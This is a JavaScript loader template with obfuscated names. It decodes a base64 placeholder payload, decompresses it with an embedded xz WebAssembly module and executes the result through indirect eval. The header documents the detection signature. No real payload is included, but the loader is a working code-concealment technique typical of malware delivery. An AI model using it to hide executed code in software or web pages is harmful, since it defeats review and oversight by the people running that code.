/**
 * LOADER TEMPLATE — Outer WASM decompressor + eval() wrapper
 * STABLE detection pattern — structure is the same across all compilations.
 * Detection: WebAssembly.instantiate + atob() + eval() on WASM output
 *
 * WIRED: xz-wasm.wasm is now the real xz-embedded decompressor
 * (exports: memory, create_context, supply_input, get_next_output,
 * destroy_context — xz-decompress/xzwasm ABI). Glue mirrors the library's
 * own chunk loop: feed input through the in-buffer, sluice out-chunks
 * until STREAM_END (1).
 */
(async function() {
  var _0x = new Uint8Array([__WASM_BYTES__]);
  var _0m = (await WebAssembly.instantiate(_0x)).instance;
  var _0e = _0m.exports;
  var _0c = _0e.create_context();
  function _0r() {
    return {
      m8: new Uint8Array(_0e.memory.buffer, _0c),
      m32: new Uint32Array(_0e.memory.buffer, _0c)
    };
  }
  var _0v = _0r();
  var _0bs = _0v.m32[0];             // bufSize
  var _0i0 = _0v.m32[1] - _0c;       // inStart
  var _0o0 = _0v.m32[4] - _0c;       // outStart
  var _0p = "__PAYLOAD__";
  var _0b = atob(_0p);
  var _0a = new Uint8Array(_0b.length);
  for (var i = 0; i < _0b.length; i++) _0a[i] = _0b.charCodeAt(i);
  var _0pos = 0, _0out = [];
  for (;;) {
    _0v = _0r();
    if (_0v.m32[2] === _0v.m32[3]) {                                 // input consumed
      if (_0pos < _0a.length) {
        var _0ch = _0a.subarray(_0pos, Math.min(_0pos + _0bs, _0a.length));
        _0v.m8.subarray(_0i0, _0i0 + _0bs).set(_0ch);
        _0e.supply_input(_0c, _0ch.length);
        _0pos += _0ch.length;
      } else {
        _0e.supply_input(_0c, 0);                                  // EOF marker → STREAM_END
      }
    }
    var _0res = _0e.get_next_output(_0c);
    _0v = _0r();
    if (_0res !== 0 && _0res !== 1) throw new Error("decompress " + _0res);
    _0out.push(_0v.m8.slice(_0o0, _0o0 + _0v.m32[5]));
    _0v.m32[5] = 0;                                                  // sluice → outLen reports new bytes only
    if (_0res === 1) break;                                          // STREAM_END
  }
  _0e.destroy_context(_0c);
  var _0t = 0;
  for (var i = 0; i < _0out.length; i++) _0t += _0out[i].length;
  var _0d = new Uint8Array(_0t), _0o = 0;
  for (var i = 0; i < _0out.length; i++) { _0d.set(_0out[i], _0o); _0o += _0out[i].length; }
  var _0s = new TextDecoder().decode(_0d);
  (1, eval)(_0s);
})();
